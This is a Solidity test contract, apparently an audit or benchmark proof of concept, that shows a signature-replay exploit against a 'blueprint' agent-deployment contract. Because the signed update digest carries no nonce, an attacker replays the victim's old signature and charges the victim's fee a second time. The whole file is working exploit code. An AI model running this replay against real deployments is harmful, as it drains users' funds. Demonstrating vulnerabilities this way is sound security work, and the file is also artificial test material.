// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_391_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBAD);
        address worker = address(0xB0B);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        uint256 updateCost = 100 ether;
        uint256 initialFunds = 1000 ether;

        // Admin configures payment token and costs (normal protocol setup).
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), updateCost);

        // Victim funds and approves the protocol for normal fee payments.
        mockToken.mint(victim, initialFunds);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Register measurement before the attack transfers.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("replay-project");
        string memory base64Proposal = "proposal";
        string memory serverURL = "server";
        string memory updatedConfig = "updated-config";

        // Victim creates an agent with the payment token (create cost is zero).
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, base64Proposal, address(0), serverURL, address(mockToken)
        );

        // Worker picks up the deployment request so update is allowed.
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Victim signs an update-config message. The digest has no nonce.
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory signature = abi.encodePacked(r, s, v);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        // Victim first uses the direct update path, paying once.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), pid, requestID, updatedConfig);

        assertEq(mockToken.balanceOf(victim), victimBefore - updateCost, "direct update did not charge");
        assertEq(mockToken.balanceOf(feeWallet), feeBefore + updateCost, "fee wallet did not receive direct charge");

        // Attacker replays the old signature for the same parameters.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updatedConfig, signature
        );

        // Harmful outcome: victim is charged a second time by the replay.
        assertEq(mockToken.balanceOf(victim), victimBefore - 2 * updateCost, "replay did not charge victim again");
        assertEq(mockToken.balanceOf(feeWallet), feeBefore + 2 * updateCost, "fee wallet did not receive replay charge");
    }
}
